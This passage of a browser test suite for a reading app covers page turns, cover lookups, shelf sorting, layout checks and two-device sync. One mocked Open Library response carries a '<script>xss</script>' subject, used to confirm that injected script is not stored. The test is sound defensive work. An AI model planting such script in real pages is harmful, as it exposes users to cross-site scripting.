  const back1 = await a.evaluate(async () => { const tm = await import('./turn.js'), v = document.querySelector('#view'), out = []; const c = tm.startTurn({ view: v, style: 'paper', dir: 1, front: document.createElement('div'), onCommit: () => out.push('commit'), onCancel: () => out.push('cancel') }); c.set(.2); c.abort(180); tm.finishNow(); await new Promise((r) => setTimeout(r, 60)); return out.join() + document.querySelectorAll('.turn-layer').length; });
  check('an interrupted cancel stays cancelled', back1 === 'cancel0', back1);
  const twice = await a.evaluate(async () => { const b = document.querySelector('#book'), ev = (t, x) => b.dispatchEvent(new PointerEvent(t, { pointerId: 1, isPrimary: true, clientX: x, clientY: 500, pointerType: 'touch' })), was = __ns.R.page; for (let i = 0; i < 2; i++) { ev('pointerdown', 340); ev('pointermove', 300); ev('pointermove', 90); ev('pointerup', 90); } await new Promise((r) => setTimeout(r, 420)); const got = __ns.R.page - was, at = Math.round(b.scrollLeft / __ns.R.W) - was, left = document.querySelectorAll('.turn-layer,.turn-snap.on').length; while (__ns.R.page > was) { __ns.turn(-1); __turnDone(); } return [got, at, left].join(); });
  check('two quick swipes turn two pages', twice === '2,2,0', twice);
  await a.waitForTimeout(100);

  // Kindle look and ink screens
  for (const pp of ['kindle', 'ink']) {
    await a.evaluate(() => document.querySelector('#rd').classList.remove('clean')); await a.click('#top button[aria-label="Display settings"]'); await a.click(`#sheet .sw button:has-text("${pp === 'ink' ? 'E-ink' : 'Kindle'}")`); await a.evaluate(() => __back()); await a.waitForTimeout(150); await shot(a, 'look-' + pp);
    const r = await a.evaluate(async () => { const tm = await import('./turn.js'), was = __ns.R.page; const p = __ns.turn(1); const moving = document.querySelectorAll('.turn-layer').length; await p; const ok = __ns.R.page === was + 1; __ns.turn(-1); __turnDone(); const st = getComputedStyle(document.querySelector('#rd')); return { style: tm.effectiveStyle('paper'), moving, ok, anim: document.getAnimations().length, bg: getComputedStyle(document.documentElement).getPropertyValue('--bg').trim() }; });
    check(pp + (pp === 'ink' ? ': black on white and nothing moves' : ': grey page, pages still turn'), pp === 'ink' ? r.style === 'none' && !r.moving && r.ok && !r.anim && r.bg === '#fff' : r.style === 'paper' && r.ok, JSON.stringify(r));
  }
  await a.evaluate(() => document.querySelector('#rd').classList.remove('clean')); await a.click('#top button[aria-label="Display settings"]'); await a.click('#sheet .sw button:has-text("Paper")'); await a.evaluate(() => __back());

  // Text selection still works
  const selOk = await a.evaluate(() => {
    const sp = window.__ns.R.spans.find((s) => s._t && s._t.length > 20);
    if (!sp || !sp.firstChild) return false;
    const r = document.createRange(); r.setStart(sp.firstChild, 0); r.setEnd(sp.firstChild, 12);
    const s = getSelection(); s.removeAllRanges(); s.addRange(r);
    return !s.isCollapsed && s.toString().length >= 10;
  });
  check('text selection still works', selOk);
  await a.evaluate(() => getSelection()?.removeAllRanges());

  // Understand this page: exact quotes, known words, nothing sent without tap
  const webBeforeUnd = webLog.length;
  await a.evaluate(() => window.__ns.understandSheet());
  await a.waitForSelector('#sheet h2:has-text("Understand this page")');
  await a.waitForSelector('#sheet .ai-off-body q');
  await a.waitForFunction(() => document.querySelector('#sheet')?.innerText.includes('EBITDA'));
  const undInfo = await a.evaluate(() => {
    const txt = document.querySelector('#sheet').innerText;
    const quotes = [...document.querySelectorAll('#sheet q')].map((q) => q.textContent);
    return { txt, quotes };
  });
  await shot(a, 'look-understand-phone');
  check('word meanings are plain sentences', !/,,|,\s*$/m.test((await a.locator('#sheet .it small').allInnerTexts()).join('\n')));
  check('understand sheet has Key sentences, exact quotes, finance/hard words, and sends nothing without tap',
    undInfo.txt.includes('Key sentences') && undInfo.quotes.length >= 2 && undInfo.txt.includes('EBITDA') && undInfo.txt.includes('Ask Gemini') && webLog.length === webBeforeUnd,
    `quotes=${undInfo.quotes.length} webDelta=${webLog.length - webBeforeUnd}`);
  await a.evaluate(() => __back());

  // Close book and verify no morph layer left behind
  await a.evaluate(() => __back());
  await a.waitForTimeout(650);
  check('close book leaves no morph layer behind', await a.evaluate(() => document.querySelectorAll('.book-morph').length === 0));

  // 2. Shelf view with 300 books + windowing + real covers checks
  await a.evaluate(() => {
    const { S } = window.__ns;
    for (let i = 0; i < 300; i++) {
      S.save('books', 's300-' + i, { title: 'Book ' + i, shelf: ['Finance', 'Philosophy', 'Fiction'][i % 3], size: 50000, pages: 120, added: Date.now() - i * 1000, pct: i % 4 === 0 ? 0.45 : 0, opened: i % 4 === 0 ? Date.now() : 0, drive: { off: 'text' } });
    }
  });
  await a.click('#viewTog button[data-v="shelf"]');
  await a.waitForTimeout(200);
  await shot(a, 'look-shelf-phone');
  const shelfStats = await a.evaluate(() => ({
    isShelf: document.querySelector('#grid').classList.contains('shelf'),
    rendered: document.querySelectorAll('#grid .bk').length,
    madeCount: document.querySelectorAll('#grid .cv .made').length,
  }));
  check('shelf with 300 books windows tiles and renders made covers', shelfStats.isShelf && shelfStats.rendered <= 60 && shelfStats.madeCount > 0, JSON.stringify(shelfStats));

  // 3. Real covers unit/mock checks: right cover taken, wrong book refused, 404/blank refused, lookup switch off = 0 requests
  const fakeJpg = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(1200, 0x7a)]);
  PAGES.set('re:openlibrary\\.org/search\\.json', { body: JSON.stringify({ docs: [
    { title: 'Completely Unrelated Cookbook', author_name: ['Chef X'], cover_i: 999999 },
    { title: 'The Intelligent Investor', author_name: ['Benjamin Graham'], cover_i: 123456 },
  ] }) });
  PAGES.set('https://covers.openlibrary.org/b/id/123456-L.jpg?default=false', { status: 404, body: '' });
  const covRes = await a.evaluate(async () => {
    const C = await window.__ns.getCov();
    const okAgree = C.agrees('The Intelligent Investor', 'Benjamin Graham', 'The Intelligent Investor', 'Benjamin Graham');
    const badAgree = C.agrees('The Intelligent Investor', 'Benjamin Graham', 'Completely Unrelated Cookbook', 'Chef X');
    const billSkip = !C.isBookForCover({ title: 'Electricity Bill March 2026', shelf: 'Other' });
    const artSkip = !C.isBookForCover({ title: 'Blog Post', web: 'https://example.com' });
    return { okAgree, badAgree, billSkip, artSkip };
  });
  const strict = await a.evaluate(async () => { const { agrees: g } = await window.__ns.getCov(); return [
    !g('Three', '', 'The Three-Body Problem', 'Cixin Liu'), !g('Three', '', 'Three', 'Someone'), !g('Reading the Statements', '', "The Business Owner's Guide to Reading and Understanding Financial Statements", 'Lita Epstein'),
    g('Dune', '', 'Dune', 'Frank Herbert'), !g('Dune', '', 'Dune Messiah', 'Frank Herbert'), g('Sapiens', '', 'Sapiens: A Brief History of Humankind', 'Yuval Noah Harari'), g('Atomic Habits', '', 'Atomic Habits (Enhanced Edition)', 'James Clear'), g('Thinking, Fast and Slow', 'Daniel Kahneman', 'Thinking, Fast and Slow', 'Daniel Kahneman')]; });
  check('a cover is only taken for the same title', strict.every(Boolean), JSON.stringify(strict));
  check('real covers agreement & books-only filter', covRes.okAgree && !covRes.badAgree && covRes.billSkip && covRes.artSkip, JSON.stringify(covRes));

  PAGES.set('re:itunes\\.apple\\.com', { body: JSON.stringify({ results: [{ trackId: 1, trackName: 'The Intelligent Investor', artistName: 'Benjamin Graham', artworkUrl100: 'https://is1.mzstatic.com/x/100x100bb.jpg' }] }) });
  const lost = await a.evaluate(async () => { const real = fetch; window.fetch = (u, o) => String(u).includes('mzstatic') ? Promise.reject(new TypeError('gone')) : real(u, o); const b = __ns.S.books.get('look-book-1'); delete b.cover; delete b.coverMiss; const C = await __ns.getCov(); await C.fetchCoverForBook('look-book-1', __ns.covCtx()); window.fetch = real; return !b.coverMiss; });
  check('a cover whose picture did not arrive is tried again later', lost && webLog.some((u) => /openlibrary/.test(u)));

  // Switch off online lookups -> 0 network requests
  const wBeforeOff = webLog.length;
  await a.evaluate(async () => {
    localStorage.setItem('ns-lookup', 'no');
    const C = await window.__ns.getCov();
    await C.fetchCoverForBook('look-book-1', window.__ns.covCtx());
  });
  check('online lookups off sends 0 cover requests', webLog.length === wBeforeOff, webLog.slice(wBeforeOff).join(' '));
  await a.evaluate(() => localStorage.removeItem('ns-lookup'));

  // 4. Reduced motion forces effectiveStyle === 'none' and disables morph
  const rmCtx = await br.newContext({ viewport: { width: 393, height: 873 }, reducedMotion: 'reduce', hasTouch: true, serviceWorkers: 'block' });
  const rmP = await rmCtx.newPage();
  await rmP.goto(HOME); await rmP.waitForFunction(() => window.__ns?.S.booted);
  const rmStyle = await rmP.evaluate(async () => (await import('./turn.js')).effectiveStyle('paper'));
  check('reduced motion forces page turn to none', rmStyle === 'none', rmStyle);
  await rmCtx.close();

  // 4b. Interrupt during opening (tap and back) + off-screen cover
  await a.evaluate(() => { document.querySelector('#lib').scrollTop = 0; });
  await a.locator('#grid .bk[data-bid="look-book-1"] .open').click();
  await a.waitForTimeout(80);
  await a.mouse.click(200, 300);
  await a.waitForTimeout(80);
  const tapInt = await a.evaluate(() => ({
    morph: document.querySelectorAll('.book-morph').length,
    stay: document.querySelector('#lib').classList.contains('stay'),
    wait: document.querySelector('#rd').classList.contains('wait'),
    rdOpen: !document.querySelector('#rd').hidden,
  }));
  check('tap during opening interrupts cleanly with no leftover layers', tapInt.morph === 0 && !tapInt.stay && !tapInt.wait && tapInt.rdOpen, JSON.stringify(tapInt));
  await a.evaluate(() => __back());
  await a.waitForTimeout(500);

  await a.locator('#now').click();
  await a.waitForTimeout(80);
  await a.evaluate(() => __back());
  await a.waitForTimeout(500);
  const backInt = await a.evaluate(() => ({
    morph: document.querySelectorAll('.book-morph').length,
    stay: document.querySelector('#lib').classList.contains('stay'),
    wait: document.querySelector('#rd').classList.contains('wait'),
    libShown: !document.querySelector('#lib').hidden,
  }));
  check('back during opening from Continue reading interrupts cleanly with no leftover layers', backInt.morph === 0 && !backInt.stay && !backInt.wait && backInt.libShown, JSON.stringify(backInt));

  // Off-screen cover open & close
  await a.evaluate(() => { const lib = document.querySelector('#lib'); lib.scrollTop = lib.scrollHeight; });
  await a.waitForTimeout(80);
  await a.evaluate(() => document.querySelector('#now').click());
  await a.waitForTimeout(120);
  const offOpen = await a.evaluate(() => ({ morph: document.querySelectorAll('.book-morph').length, rdOpen: !document.querySelector('#rd').hidden }));
  await a.evaluate(() => __back());
  await a.waitForTimeout(120);
  const offClose = await a.evaluate(() => ({ morph: document.querySelectorAll('.book-morph').length, libShown: !document.querySelector('#lib').hidden }));
  check('off-screen cover open/close leaves no morph layer', offOpen.morph === 0 && offOpen.rdOpen && offClose.morph === 0 && offClose.libShown, JSON.stringify({ offOpen, offClose }));

  // 5. Tablet two-page spread, tap targets, day/night shelf shots & all 4 sizes without horizontal overflow
  const sizes = [
    ['tab-land', { width: 1005, height: 600 }, 1.33],
    ['tab-port', { width: 600, height: 1005 }, 1.33],
    ['poco-port', { width: 393, height: 873 }, 2.75],
    ['poco-land', { width: 873, height: 393 }, 2.75],
  ];
  for (const [tag, vp, dpr] of sizes) {
    const c = await br.newContext({ viewport: vp, deviceScaleFactor: dpr, hasTouch: true, serviceWorkers: 'block' });
    await c.addInitScript(() => { localStorage.setItem('ns-token', JSON.stringify({ t: 'x', until: Date.now() + 9e6 })); localStorage.setItem('ns-linked', '1'); localStorage.setItem('ns-client', 'a.apps.googleusercontent.com'); localStorage.setItem('ns-tip', '1'); });
    const p = await c.newPage(); p.on('pageerror', (e) => errs.push('look-' + tag + ': ' + e.message));
    await p.goto(HOME); await p.waitForFunction(() => window.__ns?.S.booted);
    await p.evaluate(async () => {
      const { S } = window.__ns;
      for (let i = 0; i < 6; i++) S.save('books', 'sz-' + i, { title: 'Sample Book ' + i, author: 'Author ' + i, shelf: i < 3 ? 'Finance' : i < 5 ? 'Philosophy' : '', size: 10000, pages: 90 + i * 95, added: Date.now(), pct: i === 0 ? 0.4 : 0, opened: i === 0 ? Date.now() : 0, drive: { off: 'text' } });
      window.__ns.covCtx().library(true);
    });
    await p.click('#viewTog button[data-v="shelf"]');
    await p.waitForTimeout(150);
    const over = await p.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth + 1);
    const smallTap = await p.evaluate(() => [...document.querySelectorAll('#viewTog button, #grid.shelf .bk .open, #grid.shelf .bk .ic')].some((x) => x.getBoundingClientRect().height < 43));
    const shelfMeta = await p.evaluate(() => {
      const grid = document.querySelector('#grid');
      const heads = [...grid.querySelectorAll('h2')].map((x) => x.innerText);
      const spines = [...grid.querySelectorAll('.bk .open')].map((x) => { const r = x.getBoundingClientRect(); return { w: r.width, h: r.height }; });
      return { heads, spines, progH: document.querySelector('#grid.shelf .cv .prog')?.getBoundingClientRect().height || 0 };
    });
    if (tag === 'tab-land' || tag === 'poco-port') {
      if (tag === 'tab-land') await p.evaluate(() => document.querySelector('#grid').scrollIntoView());
      await shot(p, `look-shelf-${tag}-day`);
      await p.evaluate(() => { document.documentElement.dataset.paper = 'night'; });
      await p.waitForTimeout(100);
      await shot(p, `look-shelf-${tag}-night`);
      await p.evaluate(() => { document.documentElement.dataset.paper = 'paper'; });
    }
    if (tag === 'poco-port') {
      check('hardcover spines stand upright, progress bar is crisp, and never shows Not sorted',
        shelfMeta.spines.every((s) => s.h >= 180 && s.w >= 46 && s.w <= 66) && shelfMeta.progH <= 5 && !shelfMeta.heads.some((x) => /Not sorted/i.test(x)),
        JSON.stringify(shelfMeta));
      await p.click('#add');
      await p.waitForSelector('#sheet .imp');
      await p.waitForTimeout(450);
      const openInfo = await p.evaluate(() => ({
        cards: document.querySelectorAll('#sheet .imp').length,
        over: document.documentElement.scrollWidth > document.documentElement.clientWidth + 1,
        small: [...document.querySelectorAll('#sheet .imp, #sheet .seg button')].some((x) => x.getBoundingClientRect().height < 44),
      }));
      await shot(p, 'look-files-poco-port');
      check('Import and export sheet: large rows, nothing sticks out', openInfo.cards >= 3 && !openInfo.over && !openInfo.small, JSON.stringify(openInfo));
      await p.evaluate(() => __back());
    }
    if (tag === 'tab-land') {
      // Exact Galaxy Tab A9 fractional CSS width (1006.57px) must keep 2-page spread live & across page turns
      const fracTwo = await p.evaluate(async () => {
        const { S, openBook, turn } = window.__ns;
        const para = (i) => `Section ${i}. The central bank sets short-term interest rates to balance growth and inflation across the economy. When liquidity tightens, bond yields adjust immediately.\n\n`;
        const body = Array.from({ length: 48 }, (_, i) => para(i + 1)).join('');
        await S.putFile('frac-tab', new Blob([body], { type: 'text/plain' }));
        S.save('books', 'frac-tab', { title: 'Fractional Spread Test', shelf: 'Finance', size: body.length, pages: 1, added: Date.now(), drive: { off: 'text' } });
        document.documentElement.style.setProperty('--sl', '0.43px');
        await openBook('frac-tab');
        await new Promise((r) => setTimeout(r, 450));
        const colCount = () => {
          const b = document.querySelector('#book').getBoundingClientRect(), mid = b.left + b.width / 2;
          let left = 0, right = 0;
          for (const el of document.querySelectorAll('#flow p')) {
            for (const q of el.getClientRects()) {
              if (q.right <= b.left + 1 || q.left >= b.right - 1) continue;
              if (q.left < mid - 10) left++;
              if (q.left > mid + 10) right++;
            }
          }
          return { left, right };
        };
        const before = colCount();
        await turn(1);
        await new Promise((r) => setTimeout(r, 650));
        const after = colCount();
        document.documentElement.style.setProperty('--sl', '0px');
        return { before, after };
      });
      check('tablet landscape at fractional DPR width stays cleanly in 2-page spread across page turns',
        fracTwo.before.left > 0 && fracTwo.before.right > 0 && fracTwo.after.left > 0 && fracTwo.after.right > 0,
        JSON.stringify(fracTwo));
    }
    check(`look shelf ${tag}: no horizontal overflow and tap targets >= 44px`, !over && !smallTap, `over=${over} smallTap=${smallTap}`);
    await c.close();
  }
},
async shelves() {
  const a = await device('A', { width: 393, height: 873 }), b = await device('B', { width: 393, height: 873 });
  // 1. sorter.js must stay lazy-loaded (not loaded at launch)
  check('sorter.js not loaded at launch', await a.evaluate(() => !performance.getEntriesByType('resource').some((r) => r.name.includes('sorter.js'))));

  // 2. Seed books, papers, articles, documents; verify kind tabs & subfolder chips
  await a.evaluate(async () => {
    const S = __ns.S, now = Date.now();
    const putB = (id, o) => S.save0('books', id, { pages: 200, size: 1e5, added: now, pct: 0, pos: { p: 1, o: 0 }, auto: 2, metaAt: now, ...o, ...(o.shelf ? { dir: { k: 'd-' + (o.field || o.shelf), n: o.field || o.shelf, s: o.topic || '' }, dirAt: now } : {}), drive: { uri: 'drive:' + id, title: id + '.pdf', place: 'Google Drive', sha: 's-' + id, saved: now } }, true);
    await putB('bk1', { title: 'The Intelligent Investor', kind: 'book', shelf: 'Finance', topic: 'Investing' });
    await putB('bk2', { title: 'Option Volatility and Pricing', kind: 'book', shelf: 'Finance', topic: 'Options and trading' });
    await putB('bk3', { title: 'The Little Book of Valuation', kind: 'book', shelf: 'Finance', topic: 'Valuation' });
    await putB('bk4', { title: 'Meditations', kind: 'book', shelf: 'Philosophy', topic: 'Stoicism' });
    __ns.discCtx().refreshLib();
  });
  check('kinds row hidden when only 1 kind exists', await a.locator('#kinds').isHidden());
  check('subfolder row hidden when no shelf selected', await a.locator('#topics').isHidden());
  // Select Finance -> 3 topics in use -> subfolder row appears and filters
  await a.locator('#shelves .chip', { hasText: 'Finance' }).click();
  await a.waitForSelector('#topics .chip');
  check('subfolder row shows when shelf has 2+ topics', (await a.locator('#topics .chip').allInnerTexts()).join('|').includes('Investing') && (await a.locator('#topics .chip').allInnerTexts()).includes('Options and trading'));
  const tapSmall = await a.evaluate(() => [...document.querySelectorAll('#topics .chip, #shelves .chip')].some((x) => x.getBoundingClientRect().height < 43));
  const over393 = await a.evaluate(() => document.querySelector('#lib').scrollWidth > document.querySelector('#lib').clientWidth + 1);
  check('subfolder chips >= 44px height and no overflow at 393px', !tapSmall && !over393, `small=${tapSmall} over=${over393}`);
  await a.locator('#topics .chip', { hasText: 'Options and trading' }).click();
  check('tapping subfolder chip filters books', await a.locator('#grid .bk').count() === 1 && (await a.locator('#grid').innerText()).includes('Option Volatility'));
  // Philosophy has only 1 topic -> subfolder row stays hidden
  await a.locator('#shelves .chip', { hasText: 'Philosophy' }).click();
  check('subfolder row hidden when shelf has < 2 topics', await a.locator('#topics').isHidden());

  // 3. Add papers, documents, articles -> kinds row appears with All/Books/Papers/Articles/Documents
  await a.evaluate(async () => {
    const S = __ns.S, now = Date.now();
    const putB = (id, o) => S.save0('books', id, { pages: 20, size: 5e4, added: now, pct: 0, pos: { p: 1, o: 0 }, auto: 2, metaAt: now, ...o, ...(o.shelf ? { dir: { k: 'd-' + (o.field || o.shelf), n: o.field || o.shelf, s: o.topic || '' }, dirAt: now } : {}), drive: { uri: 'drive:' + id, title: id + '.pdf', place: 'Google Drive', sha: 's-' + id, saved: now } }, true);
    await putB('p1', { title: 'Sparse Attention LLMs', kind: 'paper', shelf: 'Research papers', field: 'AI and computing', topic: 'Language models' });
    await putB('p2', { title: 'Object Detection ViT', kind: 'paper', shelf: 'Research papers', field: 'AI and computing', topic: 'Vision' });
    await putB('p3', { title: 'Implied Volatility Skew', kind: 'paper', shelf: 'Research papers', field: 'Finance', topic: 'Options and volatility' });
    await putB('d1', { title: 'Electricity Bill May', kind: 'document', shelf: 'Bills and receipts' });
    await putB('a1', { title: 'Cash Flow Essay', kind: 'article', web: 'https://example.com/cf', shelf: 'Finance' });
    __ns.discCtx().refreshLib();
  });
  await a.locator('#shelves .chip', { hasText: 'All' }).first().click();
  await a.waitForSelector('#kinds .chip');
  const kLabels = await a.locator('#kinds .chip').allInnerTexts();
  check('kinds row shows All/Books/Papers/Articles/Documents', ['All', 'Books', 'Papers', 'Articles', 'Documents'].every((x) => kLabels.includes(x)), kLabels.join());
  const stray = await a.evaluate(() => { const w = document.createTreeWalker(document.body, 4), out = []; let n; while ((n = w.nextNode())) if (/^\s*(null|undefined|NaN|\[object \w+\])\s*$/.test(n.data)) out.push(n.parentElement.className + ':' + n.data); return out; });
  check('no stray words on the screen', !stray.length, stray.slice(0, 5).join());
  // Switch to Papers -> shows paper fields, tapping AI and computing shows paper topics
  await a.locator('#kinds .chip', { hasText: 'Papers' }).click();
  const pFields = await a.locator('#shelves .chip').allInnerTexts();
  check('Papers tab shows the folders with papers', pFields.includes('AI and computing') && pFields.includes('Finance'), pFields.join());
  await a.locator('#shelves .chip', { hasText: 'AI and computing' }).click();
  await a.waitForSelector('#topics .chip');
  check('a folder shows its subfolders', (await a.locator('#topics .chip').allInnerTexts()).includes('Language models'));
  // Screenshot at 393px with kind tabs + shelf chips + subfolder chips visible
  await a.locator('#kinds .chip', { hasText: 'Books' }).click();
  await a.locator('#shelves .chip', { hasText: 'Finance' }).click();
  await a.waitForSelector('#topics .chip');
  await shot(a, 'shelves-393');

  // Also screenshot at 1005x600
  await a.setViewportSize({ width: 1005, height: 600 });
  await a.waitForTimeout(150);
  const over1005 = await a.evaluate(() => document.querySelector('#lib').scrollWidth > document.querySelector('#lib').clientWidth + 1);
  check('no overflow at 1005x600', !over1005);
  await shot(a, 'shelves-1005');
  await a.setViewportSize({ width: 393, height: 873 });

  // 4. Book sheet: all shelves in suggestions, Topic & Kind fields, hand-placed book NEVER moved by sortOld
  await a.evaluate(() => __ns.bookSheet('bk4'));
  await a.waitForFunction(() => document.querySelectorAll('#shelfs option').length >= 25);
  const optCount = await a.evaluate(() => document.querySelectorAll('#shelfs option').length);
  check('book sheet shelf suggestions include all shelves', optCount >= 25, String(optCount));
  await a.fill('[aria-label="Shelf"]', 'Custom Hand Shelf');
  await a.fill('[aria-label="Topic"]', 'Custom Hand Topic');
  await a.keyboard.press('Escape');
  await a.waitForTimeout(100);
  const handMeta = await a.evaluate(() => { const x = __ns.S.books.get('bk4'); return { shelf: x.shelf, topic: x.topic, shelfBy: x.shelfBy }; });
  check('hand edit records shelfBy=me and topic', handMeta.shelf === 'Custom Hand Shelf' && handMeta.topic === 'Custom Hand Topic' && handMeta.shelfBy === 'me', JSON.stringify(handMeta));
  // Reset auto=0 and run sortOld -> must NEVER move hand-placed book or overwrite existing shelf on old auto=1 book
  await a.evaluate(async () => {
    const S = __ns.S, bk = S.books.get('bk4'); bk.auto = 0; await S.save0('books', 'bk4', bk, true);
    const oldBk = S.books.get('bk1'); oldBk.auto = 1; oldBk.shelf = 'Legacy Shelf'; oldBk.topic = undefined; delete oldBk.shelfBy; await S.save0('books', 'bk1', oldBk, true);
    await S.putFile('bk4', new Blob(['Balance sheet EBITDA valuation options trading'], { type: 'text/plain' }));
    await S.putFile('bk1', new Blob(['Balance sheet EBITDA valuation options trading'], { type: 'text/plain' }));
    await __ns.sortOld();
  });
  const afterSort = await a.evaluate(() => ({ h: __ns.S.books.get('bk4').shelf, old: __ns.S.books.get('bk1').shelf }));
  check('hand-placed book and old book shelf never moved by sortOld', afterSort.h === 'Custom Hand Shelf' && afterSort.old === 'Legacy Shelf', JSON.stringify(afterSort));

  // things already in the library before kinds existed: a paper and a bill find their place, their old shelf name stays
  await a.evaluate(async () => {
    const S = __ns.S, now = Date.now(), put = async (id, title, text) => { await S.save0('books', id, { title, pages: 12, size: 1e4, added: now, pct: 0, pos: { p: 1, o: 0 }, auto: 1, metaAt: now, shelf: 'Finance', drive: { off: 'text' } }, true); await S.putFile(id, new Blob([text], { type: 'text/plain' })); };
    await put('oldp', '2306.01234v2', 'arXiv:2306.01234v2 [cs.CL] 5 Jun 2023\n\nEfficient Routing for Sparse Transformers. J. Doe et al.\n\nAbstract\n\nWe present a method for routing tokens in language models [1, 2].\n\n1 Introduction\n\nReferences\n\n[1] A. Roe. Proceedings of NeurIPS, 2020.');
    await put('oldb', 'inv_8891', 'TAX INVOICE GSTIN 29ABCDE1234F1Z5 Invoice No 8891\n\nQty Rate Amount CGST 9% SGST 9% Total Payable');
    await __ns.sortOld();
  });
  const oldKinds = await a.evaluate(() => ['oldp', 'oldb'].map((i) => { const x = __ns.S.books.get(i); return [x.kind, x.shelf, x.field].join(':'); }).join(' '));
  check('a paper and a bill from before find their kind', /^paper:Finance:AI/.test(oldKinds) && /document:Finance/.test(oldKinds), oldKinds);

  // 5. Sync of topic, kind, field, shelfBy to Device B
  await sync(a); await sync(b);
  const synced = await b.evaluate(() => ({
    bk4: { shelf: __ns.S.books.get('bk4')?.shelf, topic: __ns.S.books.get('bk4')?.topic, shelfBy: __ns.S.books.get('bk4')?.shelfBy },
    p1: { kind: __ns.S.books.get('p1')?.kind, shelf: __ns.S.books.get('p1')?.shelf, field: __ns.S.books.get('p1')?.field, topic: __ns.S.books.get('p1')?.topic }
  }));
  check('topic, kind, field, shelfBy sync to second device', synced.bk4.topic === 'Custom Hand Topic' && synced.bk4.shelfBy === 'me' && synced.p1.kind === 'paper' && synced.p1.field === 'AI and computing' && synced.p1.topic === 'Language models', JSON.stringify(synced));

  // 6. Online Open Library fallback: dropped connection is NOT a miss; then succeeds when back online
  await a.evaluate(async () => {
    const S = __ns.S, now = Date.now();
    const b1 = S.books.get('bk1'); b1.topic = 'Investing'; await S.save0('books', 'bk1', b1, true);
    await S.save0('books', 'ol1', { title: 'Chip War - Chris Miller', kind: 'book', pages: 400, size: 1e5, added: now, pct: 0, pos: { p: 1, o: 0 }, auto: 2, metaAt: now, drive: { uri: 'drive:ol1', title: 'Chip War.pdf', place: 'Google Drive', sha: 's-ol1', saved: now } }, true);
  });
  // No PAGES entry -> server returns 404 X-Err: web (dropped connection)
  await a.evaluate(() => __ns.sortOnline({ gapMs: 0, max: 1 }));
  const notMissed = await a.evaluate(async () => { const { isMissed } = await import('./sorter.js'); return !isMissed('ol1') && !__ns.S.books.get('ol1').shelf; });
  check('dropped connection is NOT recorded as a miss', notMissed);
  // Now provide Open Library response -> succeeds and maps to fixed shelf/topic (no raw XSS stored)
  PAGES.set('re:^https://openlibrary\\.org/search\\.json\\?.*Chip', {
    type: 'application/json',
    body: Buffer.from(JSON.stringify({ docs: [{ title: 'Chip War', author_name: ['Chris Miller'], subject: ['Semiconductors', 'Microprocessors', '<script>xss</script>'] }] }))
  });
  await a.evaluate(() => __ns.sortOnline({ gapMs: 0, max: 1 }));
  const olGot = await a.evaluate(() => ({ shelf: __ns.S.books.get('ol1')?.shelf, topic: __ns.S.books.get('ol1')?.topic }));
  check('Open Library subjects fill shelf/topic when connection returns', olGot.shelf === 'Technology' && olGot.topic === 'Hardware and chips', JSON.stringify(olGot));
},
async match() { // JOB D (match.js + namer.js + covers.js) & JOB B (parallel Apple + OL Discover search) using real trimmed responses
  const FX = {
    apBrowser: [
      { trackId: 595184031, trackName: 'The Browser Book of Quotations', artistName: 'Robert Cottrell', releaseDate: '2012-01-20T08:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/Publication/v4/45/11/5e/a/100x100bb.jpg', description: 'The 300 most intelligent amusing things ever said about any subject at any time', genres: ['Quotations', 'Books', 'Reference'] },
      { trackId: 704802891, trackName: 'High Performance Browser Networking', artistName: 'Ilya Grigorik', releaseDate: '2013-09-11T07:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/Publication6/v4/eb/4b/fd/a/100x100bb.jpg', description: 'How prepared are you to build fast and efficient web applications? This eloquent book provides what every web developer should know about the network.', genres: ['Internet', 'Books', 'Computers & Internet'] },
      { trackId: 6444660449, trackName: 'Building Browser Extensions', artistName: 'Matt Frisbie', releaseDate: '2022-11-22T08:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/Publication112/v4/8b/96/d5/a/100x100bb.jpg', description: 'Web developers today have plenty of experience building web apps.&#xa0;This book provides a complete reference for modern browser extensions.', genres: ['Internet', 'Books'] },
    ],
    olBrowser: {
      numFound: 800,
      docs: [
        { key: '/works/OL19547654W', title: "The Browser Hacker's Handbook", author_name: ['Wade Alcorn', 'Christian Frichot'], first_publish_year: 2014, cover_i: 8514009, number_of_pages_median: 648, subject: ['Hackers', 'Browsers (computer programs)'] },
        { key: '/works/OL17581297W', title: 'High Performance Browser Networking', author_name: ['Ilya Grigorik'], first_publish_year: 2013, cover_i: 7863302, ratings_average: 5, ratings_count: 1, number_of_pages_median: 400, subject: ['Computer networks'] },
        { key: '/works/OL1908787W', title: "Browser's Ecstasy", author_name: ["Geoffrey O'Brien"], first_publish_year: 2000, cover_i: 845041, ratings_average: 4, ratings_count: 1, number_of_pages_median: 157, subject: ['Literature', 'Books and reading'], first_sentence: ['A FEW MOMENTS EARLIER our talk had taken a peculiar turn.'] },
      ],
    },
    olBrowserPage2: {
      numFound: 800,
      docs: [
        { key: '/works/OL17581297W', title: 'High Performance Browser Networking', author_name: ['Ilya Grigorik'], first_publish_year: 2013, number_of_pages_median: 400, subject: ['Computer networks'] },
        { key: '/works/OL9999999W', title: 'Web Browser Engineering', author_name: ['Pavel Panchekha'], first_publish_year: 2024, number_of_pages_median: 420, subject: ['Web browsers'] },
      ],
    },
    apNotes: [
      { trackId: 1282987854, trackName: 'Notes from the Underground', artistName: 'Fyodor Dostoevsky', releaseDate: '2017-09-01T07:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/a/100x100bb.jpg', description: 'In "Notes from Underground" by Fyodor Dostoyevsky.<br /><br />\nThe hero of the "underground" is a retired clerk.', genres: ['Classics', 'Books'] },
      { trackId: 6444766022, trackName: 'Notes from Underground', artistName: 'Fyodor Dostoyevsky', releaseDate: '2022-01-01T00:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/b/100x100bb.jpg', description: 'Classic novella.', genres: ['Classics', 'Books'] },
      { trackId: 1217889494, trackName: 'Notes from the underground', artistName: 'Feodor Dostoevsky', releaseDate: '2017-03-21T07:00:00Z', artworkUrl100: 'https://is1-ssl.mzstatic.com/image/thumb/c/100x100bb.jpg', description: 'I am a sick man.', genres: ['Fiction & Literature', 'Books'] },
    ],
    olNotesBug: {
      docs: [
        { key: '/works/OL1W', title: 'Записки изъ подполья', author_name: ['Фёдор Михайлович Достоевский'], edition_count: 12 },
